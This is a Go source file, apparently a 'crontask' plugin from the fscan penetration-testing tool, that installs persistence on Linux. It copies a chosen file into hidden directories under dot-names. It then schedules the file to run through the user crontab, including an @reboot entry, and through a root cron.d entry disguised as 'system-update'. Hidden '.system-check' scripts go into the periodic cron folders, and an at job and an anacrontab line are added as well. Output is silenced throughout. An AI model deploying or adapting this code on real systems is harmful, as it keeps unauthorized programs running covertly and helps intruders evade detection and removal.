//go:build (plugin_crontask || !plugin_selective) && linux && !no_local

package local

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"runtime"
	"strings"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// CronTaskPlugin
//
// -
// -
// -
type CronTaskPlugin struct {
	plugins.BasePlugin
	targetFile string
}

// NewCronTaskPlugin
func NewCronTaskPlugin() *CronTaskPlugin {
	return &CronTaskPlugin{
		BasePlugin: plugins.NewBasePlugin("crontask"),
	}
}

// Scan  -
func (p *CronTaskPlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *plugins.Result {
	var output strings.Builder

	if runtime.GOOS != "linux" {
		return &plugins.Result{
			Success: false,
			Output:  "Linux",
			Error:   fmt.Errorf(": %s", runtime.GOOS),
		}
	}

	// config
	p.targetFile = config.PersistenceTargetFile
	if p.targetFile == "" {
		return &plugins.Result{
			Success: false,
			Output:  " -persistence-file ",
			Error:   fmt.Errorf(""),
		}
	}

	//
	if _, err := os.Stat(p.targetFile); os.IsNotExist(err) {
		return &plugins.Result{
			Success: false,
			Output:  fmt.Sprintf(": %s", p.targetFile),
			Error:   err,
		}
	}

	// crontab
	if _, err := exec.LookPath("crontab"); err != nil {
		return &plugins.Result{
			Success: false,
			Output:  "crontab",
			Error:   err,
		}
	}

	output.WriteString("===  ===\n")
	output.WriteString(fmt.Sprintf(": %s\n\n", p.targetFile))

	var successCount int

	// 1.
	persistPath, err := p.copyToPersistPath()
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ : %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ : %s\n", persistPath))
		successCount++
	}

	// 2. crontab
	err = p.addUserCronJob(persistPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ cron: %v\n", err))
	} else {
		output.WriteString("✓ crontab\n")
		successCount++
	}

	// 3. cron
	systemCronFiles, err := p.addSystemCronJobs(persistPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ cron: %v\n", err))
	} else {
		output.WriteString(fmt.Sprintf("✓ cron: %s\n", strings.Join(systemCronFiles, ", ")))
		successCount++
	}

	// 4. at
	err = p.addAtJob(persistPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ at: %v\n", err))
	} else {
		output.WriteString("✓ at\n")
		successCount++
	}

	// 5. anacron
	err = p.addAnacronJob(persistPath)
	if err != nil {
		output.WriteString(fmt.Sprintf("✗ anacron: %v\n", err))
	} else {
		output.WriteString("✓ anacron\n")
		successCount++
	}

	//
	output.WriteString(fmt.Sprintf("\n: (%d) (%d)\n", successCount, 5))

	if successCount > 0 {
		common.LogSuccess(i18n.Tr("crontask_success", successCount))
	}

	return &plugins.Result{
		Success: successCount > 0,
		Output:  output.String(),
		Error:   nil,
	}
}

// copyToPersistPath
func (p *CronTaskPlugin) copyToPersistPath() (string, error) {
	//
	persistDirs := []string{
		"/tmp/.system",
		"/var/tmp/.cache",
		"/opt/.local",
	}

	//
	if usr, err := user.Current(); err == nil {
		userDirs := []string{
			filepath.Join(usr.HomeDir, ".local", "bin"),
			filepath.Join(usr.HomeDir, ".cache"),
		}
		persistDirs = append(userDirs, persistDirs...)
	}

	var targetDir string
	for _, dir := range persistDirs {
		if err := os.MkdirAll(dir, 0755); err == nil {
			targetDir = dir
			break
		}
	}

	if targetDir == "" {
		return "", fmt.Errorf("")
	}

	//
	basename := filepath.Base(p.targetFile)
	hiddenName := "." + strings.TrimSuffix(basename, filepath.Ext(basename))
	if p.isScriptFile() {
		hiddenName += ".sh"
	}

	targetPath := filepath.Join(targetDir, hiddenName)

	//
	err := p.copyFile(p.targetFile, targetPath)
	if err != nil {
		return "", err
	}

	//
	_ = os.Chmod(targetPath, 0755)

	return targetPath, nil
}

// copyFile
func (p *CronTaskPlugin) copyFile(src, dst string) error {
	sourceData, err := os.ReadFile(src)
	if err != nil {
		return err
	}
	return os.WriteFile(dst, sourceData, 0755)
}

// addUserCronJob crontab
func (p *CronTaskPlugin) addUserCronJob(execPath string) error {
	// crontab
	cmd := exec.Command("crontab", "-l")
	currentCrontab, _ := cmd.Output()

	// cron
	cronJobs := p.generateCronJobs(execPath)
	newCrontab := string(currentCrontab)

	for _, job := range cronJobs {
		if !strings.Contains(newCrontab, execPath) {
			if newCrontab != "" && !strings.HasSuffix(newCrontab, "\n") {
				newCrontab += "\n"
			}
			newCrontab += job + "\n"
		}
	}

	// crontab
	cmd = exec.Command("crontab", "-")
	cmd.Stdin = strings.NewReader(newCrontab)
	return cmd.Run()
}

// addSystemCronJobs cron
func (p *CronTaskPlugin) addSystemCronJobs(execPath string) ([]string, error) {
	cronDirs := []string{
		"/etc/cron.d",
		"/etc/cron.hourly",
		"/etc/cron.daily",
		"/etc/cron.weekly",
		"/etc/cron.monthly",
	}

	var modified []string

	// cron.d
	cronFile := filepath.Join("/etc/cron.d", "system-update")
	cronContent := fmt.Sprintf("*/5 * * * * root %s >/dev/null 2>&1\n", execPath)
	if err := os.WriteFile(cronFile, []byte(cronContent), 0644); err == nil {
		modified = append(modified, cronFile)
	}

	// cron
	for _, cronDir := range cronDirs[1:] { // cron.d
		if _, err := os.Stat(cronDir); os.IsNotExist(err) {
			continue
		}

		scriptFile := filepath.Join(cronDir, ".system-check")
		scriptContent := fmt.Sprintf("#!/bin/bash\n%s >/dev/null 2>&1 &\n", execPath)

		if err := os.WriteFile(scriptFile, []byte(scriptContent), 0755); err == nil {
			modified = append(modified, scriptFile)
		}
	}

	if len(modified) == 0 {
		return nil, fmt.Errorf("cron")
	}

	return modified, nil
}

// addAtJob at
func (p *CronTaskPlugin) addAtJob(execPath string) error {
	// at
	if _, err := exec.LookPath("at"); err != nil {
		return err
	}

	// 5
	atCommand := fmt.Sprintf("echo '%s >/dev/null 2>&1' | at now + 5 minutes", execPath)
	cmd := exec.Command("sh", "-c", atCommand)
	return cmd.Run()
}

// addAnacronJob anacron
func (p *CronTaskPlugin) addAnacronJob(execPath string) error {
	anacronFile := "/etc/anacrontab"

	// anacrontab
	if _, err := os.Stat(anacronFile); os.IsNotExist(err) {
		return err
	}

	//
	content := ""
	if data, err := os.ReadFile(anacronFile); err == nil {
		content = string(data)
	}

	//
	if strings.Contains(content, execPath) {
		return nil
	}

	//
	anacronLine := fmt.Sprintf("1\t5\tsystem.update\t%s >/dev/null 2>&1", execPath)
	if !strings.HasSuffix(content, "\n") && content != "" {
		content += "\n"
	}
	content += anacronLine + "\n"

	return os.WriteFile(anacronFile, []byte(content), 0644)
}

// generateCronJobs cron
func (p *CronTaskPlugin) generateCronJobs(execPath string) []string {
	baseCmd := execPath
	if p.isScriptFile() {
		baseCmd = fmt.Sprintf("bash %s", execPath)
	}
	baseCmd += " >/dev/null 2>&1"

	return []string{
		// 5
		fmt.Sprintf("*/5 * * * * %s", baseCmd),
		//
		fmt.Sprintf("0 * * * * %s", baseCmd),
		//
		fmt.Sprintf("0 0 * * * %s", baseCmd),
		//
		fmt.Sprintf("@reboot %s", baseCmd),
	}
}

// isScriptFile
func (p *CronTaskPlugin) isScriptFile() bool {
	ext := strings.ToLower(filepath.Ext(p.targetFile))
	return ext == ".sh" || ext == ".bash" || ext == ".zsh"
}

func init() {
	RegisterLocalPlugin("crontask", func() Plugin {
		return NewCronTaskPlugin()
	})
}
